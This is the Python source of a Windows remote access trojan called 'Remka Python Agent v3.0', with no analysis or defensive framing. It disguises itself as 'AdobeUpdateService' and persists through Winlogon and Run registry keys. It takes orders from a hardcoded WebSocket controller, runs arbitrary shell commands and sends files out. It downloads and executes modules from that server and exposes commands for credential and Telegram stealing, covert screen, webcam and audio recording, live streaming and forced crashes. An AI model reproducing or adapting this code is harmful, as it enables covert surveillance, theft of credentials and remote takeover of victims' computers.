# Remka Python Agent v3.0 - Modular Architecture
# Core agent with dynamic module loading

import os
import sys
import json
import time
import socket
import asyncio
import platform
import subprocess
import threading
import shutil
import winreg
import ctypes
import base64
import hashlib
import urllib.request
from pathlib import Path
from datetime import datetime

# ============== Crypto ==============
MASTER_KEY = "iausdfgawiIUIIIiausdfgawiIUIII00"
AUTH_PHRASE = "imratkilyfi"

def xor_encrypt(data: bytes, key: bytes) -> bytes:
    return bytes([b ^ key[i % len(key)] for i, b in enumerate(data)])

def encrypt_message(plaintext: str) -> str:
    iv = os.urandom(16)
    combined_key = MASTER_KEY.encode() + iv
    encrypted = xor_encrypt(plaintext.encode(), combined_key)
    return iv.hex() + ":" + encrypted.hex()

def decrypt_message(ciphertext: str) -> str:
    try:
        iv, encrypted = ciphertext.split(":")
        iv = bytes.fromhex(iv)
        encrypted = bytes.fromhex(encrypted)
        combined_key = MASTER_KEY.encode() + iv
        return xor_encrypt(encrypted, combined_key).decode('utf-8')
    except: return ""

def get_auth_token() -> str:
    return encrypt_message(AUTH_PHRASE)

# ============== Configuration ==============
WS_HOST = "192.168.1.215"
WS_PORT = 8765
HTTP_PORT = 8080
SVC_NAME = "AdobeUpdateService"
RESOURCES_DIR = Path(__file__).parent.absolute()
MODULES_DIR = RESOURCES_DIR / "modules"

# Available modules
AVAILABLE_MODULES = ["executor", "screen", "camera", "broadcast", "collector", "notify"]

# ============== Module Manager ==============
class ModuleManager:
    def __init__(self, http_host, http_port):
        self.http_host = http_host
        self.http_port = http_port
        self.loaded_modules = {}
        MODULES_DIR.mkdir(exist_ok=True)
    
    def is_installed(self, module_name):
        return (MODULES_DIR / f"{module_name}.py").exists()
    
    def get_installed(self):
        return [m for m in AVAILABLE_MODULES if self.is_installed(m)]
    
    def install(self, module_name):
        """Download and install module from server"""
        if module_name not in AVAILABLE_MODULES:
            return {"error": f"Unknown module: {module_name}"}
        
        url = f"http://{self.http_host}:{self.http_port}/agents/{module_name}.py"
        req = urllib.request.Request(url)
        req.add_header('X-Remka-Auth', get_auth_token())
        
        try:
            with urllib.request.urlopen(req, timeout=30) as r:
                content = r.read()
            
            module_path = MODULES_DIR / f"{module_name}.py"
            with open(module_path, 'wb') as f:
                f.write(content)
            
            return {"status": "ok", "module": module_name}
        except Exception as e:
            return {"error": str(e)}
    
    def uninstall(self, module_name):
        """Remove module"""
        module_path = MODULES_DIR / f"{module_name}.py"
        try:
            if module_path.exists():
                module_path.unlink()
            if module_name in self.loaded_modules:
                del self.loaded_modules[module_name]
            return {"status": "ok"}
        except Exception as e:
            return {"error": str(e)}
    
    def load(self, module_name):
        """Import module into memory"""
        if module_name in self.loaded_modules:
            return self.loaded_modules[module_name]
        
        module_path = MODULES_DIR / f"{module_name}.py"
        if not module_path.exists():
            return None
        
        try:
            import importlib.util
            spec = importlib.util.spec_from_file_location(module_name, module_path)
            module = importlib.util.module_from_spec(spec)
            spec.loader.exec_module(module)
            self.loaded_modules[module_name] = module
            return module
        except Exception as e:
            print(f"Failed to load module {module_name}: {e}")
            return None

# ============== Utility ==============
def log(msg):
    print(f"[{datetime.now().strftime('%H:%M:%S')}] {msg}")

def get_pc_id():
    hostname = socket.gethostname()
    try:
        output = subprocess.check_output("wmic csproduct get uuid", shell=True, stderr=subprocess.DEVNULL).decode()
        uuid_val = output.split('\n')[1].strip()
        return f"{hostname}_{uuid_val}"
    except:
        return f"{hostname}_unknown"

def exec_cmd(cmd, timeout=30):
    try:
        proc = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, 
                               stdin=subprocess.PIPE, creationflags=0x08000000)
        out, err = proc.communicate(timeout=timeout)
        return out.decode('cp866', errors='ignore') + err.decode('cp866', errors='ignore')
    except subprocess.TimeoutExpired:
        proc.kill()
        return "Timeout"
    except Exception as e:
        return str(e)

# ============== Persistence ==============
def install_persistence():
    try:
        script_path = str(Path(__file__).absolute())
        pythonw = Path(sys.executable).parent / "pythonw.exe"
        cmd = f'"{pythonw}" "{script_path}"'
        
        try:
            key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon", 0, winreg.KEY_ALL_ACCESS)
            shell, _ = winreg.QueryValueEx(key, "Shell")
            if cmd not in shell:
                winreg.SetValueEx(key, "Shell", 0, winreg.REG_SZ, f"{shell}, {cmd}")
            winreg.CloseKey(key)
            return True
        except:
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(key, SVC_NAME, 0, winreg.REG_SZ, cmd)
            winreg.CloseKey(key)
            return True
    except:
        return False

def remove_persistence():
    try:
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
        winreg.DeleteValue(key, SVC_NAME)
        winreg.CloseKey(key)
        return True
    except:
        return False

# ============== Built-in Commands ==============
def cmd_lock():
    ctypes.windll.user32.LockWorkStation()
    return {"status": "ok"}

def cmd_shutdown():
    os.system("shutdown /s /t 0")
    return {"status": "ok"}

def cmd_restart():
    os.system("shutdown /r /t 0")
    return {"status": "ok"}

def cmd_list_dir(cwd):
    try:
        items = []
        for entry in Path(cwd).iterdir():
            items.append({"name": entry.name, "is_dir": entry.is_dir(), 
                         "size": entry.stat().st_size if entry.is_file() else 0})
        return {"cwd": cwd, "items": items}
    except Exception as e:
        return {"error": str(e)}

def cmd_download_file(path):
    try:
        with open(path, 'rb') as f:
            data = f.read()
        return {"data": base64.b64encode(data).decode(), "filename": Path(path).name, "size": len(data)}
    except Exception as e:
        return {"error": str(e)}

def cmd_clipboard_get():
    try:
        import pyperclip
        return {"text": pyperclip.paste()}
    except:
        return {"error": "pyperclip not installed"}

def cmd_clipboard_set(text):
    try:
        import pyperclip
        pyperclip.copy(text)
        return {"status": "ok"}
    except:
        return {"error": "pyperclip not installed"}

def cmd_open_url(url):
    os.system(f'start "" "{url}"')
    return {"status": "ok"}

# ============== Agent Class ==============
class Agent:
    def __init__(self):
        self.pc_id = get_pc_id()
        self.cwd = str(Path.home())
        self.ws = None
        self.modules = ModuleManager(WS_HOST, HTTP_PORT)
        log(f"[*] Agent initialized: {self.pc_id}")
        install_persistence()

    async def connect(self):
        # Install deps
        try:
            subprocess.check_call([sys.executable, '-m', 'pip', 'install', 'websockets', '-q'], 
                                 creationflags=0x08000000)
        except: pass
        
        import websockets
        
        uri = f"ws://{WS_HOST}:{WS_PORT}"
        while True:
            try:
                log(f"[*] Connecting to {uri}...")
                async with websockets.connect(uri) as websocket:
                    self.ws = websocket
                    
                    info = {
                        "hostname": socket.gethostname(),
                        "os": platform.system() + " " + platform.release(),
                        "username": os.getlogin(),
                        "ip": socket.gethostbyname(socket.gethostname()),
                        "modules": self.modules.get_installed()
                    }
                    
                    reg_msg = {"type": "register", "pc_id": self.pc_id, "info": info}
                    await websocket.send(encrypt_message(json.dumps(reg_msg)))
                    log(f"[+] Connected, modules: {info['modules']}")
                    
                    async for message in websocket:
                        try:
                            decrypted = decrypt_message(message)
                            if not decrypted: continue
                            data = json.loads(decrypted)
                            asyncio.create_task(self.handle_command(data))
                        except Exception as e:
                            log(f"[-] Error: {e}")
                            
            except Exception as e:
                log(f"[-] Connection error: {e}")
                await asyncio.sleep(5)

    async def handle_command(self, data):
        cmd_id = data.get("id", "")
        command = data.get("command", "")
        params = data.get("params", {})
        
        log(f"[CMD] {command}")
        result = {}
        
        try:
            # Module management
            if command == "install_module":
                result = self.modules.install(params.get("module"))
            elif command == "uninstall_module":
                result = self.modules.uninstall(params.get("module"))
            elif command == "list_modules":
                result = {"installed": self.modules.get_installed(), "available": AVAILABLE_MODULES}
            
            # Built-in commands
            elif command == "execute_cmd":
                result = {"output": exec_cmd(params.get("cmd", ""))}
            elif command == "list_dir":
                result = cmd_list_dir(self.cwd)
            elif command == "change_dir":
                new_path = params.get("path", "")
                if Path(new_path).exists():
                    self.cwd = str(Path(new_path).absolute())
                    result = cmd_list_dir(self.cwd)
                else:
                    result = {"error": "Path not found"}
            elif command == "download_file":
                result = cmd_download_file(params.get("path", ""))
            elif command == "lock":
                result = cmd_lock()
            elif command == "shutdown":
                result = cmd_shutdown()
            elif command == "restart":
                result = cmd_restart()
            elif command == "clipboard_get":
                result = cmd_clipboard_get()
            elif command == "clipboard_set":
                result = cmd_clipboard_set(params.get("text", ""))
            elif command == "open_url":
                result = cmd_open_url(params.get("url", ""))
            elif command == "uninstall":
                result = {"status": "ok" if remove_persistence() else "failed"}
            elif command == "reinstall":
                result = {"status": "ok" if install_persistence() else "failed"}
            elif command == "selfdestruct":
                remove_persistence()
                os._exit(0)
            
            # Module-based commands
            elif command == "screenshot":
                mod = self.modules.load("screen")
                if mod: result = mod.screenshot()
                else: result = {"error": "screen module not installed"}
            
            elif command == "record_screen":
                mod = self.modules.load("screen")
                if mod: result = mod.record_screen(params.get("duration", 10), params.get("quality", "medium"))
                else: result = {"error": "screen module not installed"}
            
            elif command == "record_webcam":
                mod = self.modules.load("camera")
                if mod: result = mod.record_webcam(params.get("duration", 10))
                else: result = {"error": "camera module not installed"}
            
            elif command == "record_audio":
                mod = self.modules.load("camera")
                if mod: result = mod.record_audio(params.get("duration", 10))
                else: result = {"error": "camera module not installed"}
            
            elif command == "start_screen_stream":
                mod = self.modules.load("broadcast")
                if mod: result = mod.start_screen_stream(params.get("stream_key"), params.get("platform", "twitch"))
                else: result = {"error": "broadcast module not installed"}
            
            elif command == "start_webcam_stream":
                mod = self.modules.load("broadcast")
                if mod: result = mod.start_webcam_stream(params.get("stream_key"), params.get("platform", "twitch"))
                else: result = {"error": "broadcast module not installed"}
            
            elif command == "stop_stream":
                mod = self.modules.load("broadcast")
                if mod: result = mod.stop_stream()
                else: result = {"error": "broadcast module not installed"}
            
            elif command == "stealer":
                mod = self.modules.load("collector")
                if mod: result = mod.run_stealer()
                else: result = {"error": "collector module not installed"}
            
            elif command == "steal_telegram":
                mod = self.modules.load("collector")
                if mod: result = mod.steal_telegram()
                else: result = {"error": "collector module not installed"}
            
            elif command == "processes":
                mod = self.modules.load("executor")
                if mod: result = {"processes": mod.list_processes()}
                else: result = {"error": "executor module not installed"}
            
            elif command == "kill_process":
                mod = self.modules.load("executor")
                if mod: result = mod.kill_process(params.get("pid"))
                else: result = {"error": "executor module not installed"}
            
            elif command == "show_notification":
                mod = self.modules.load("notify")
                if mod: result = mod.show_notification(params.get("title"), params.get("message"))
                else: result = {"error": "notify module not installed"}
            
            elif command == "show_message":
                mod = self.modules.load("notify")
                if mod: result = mod.show_message(params.get("title"), params.get("text"))
                else: result = {"error": "notify module not installed"}
            
            elif command == "vol_max":
                mod = self.modules.load("notify")
                if mod: result = mod.vol_max()
                else: result = {"error": "notify module not installed"}
            
            elif command == "vol_min":
                mod = self.modules.load("notify")
                if mod: result = mod.vol_min()
                else: result = {"error": "notify module not installed"}
            
            elif command == "screamer":
                mod = self.modules.load("notify")
                if mod: result = mod.run_screamer(params.get("image"), params.get("sound"), params.get("duration", 5))
                else: result = {"error": "notify module not installed"}
            
            elif command == "bsod":
                mod = self.modules.load("notify")
                if mod: result = mod.do_bsod()
                else: result = {"error": "notify module not installed"}
            
            else:
                result = {"error": f"Unknown command: {command}"}
                
        except Exception as e:
            result = {"error": str(e)}
        
        # Send response
        if self.ws:
            resp = {"type": "response", "id": cmd_id, "result": result}
            try:
                await self.ws.send(encrypt_message(json.dumps(resp)))
            except:
                pass

if __name__ == "__main__":
    agent = Agent()
    asyncio.run(agent.connect())
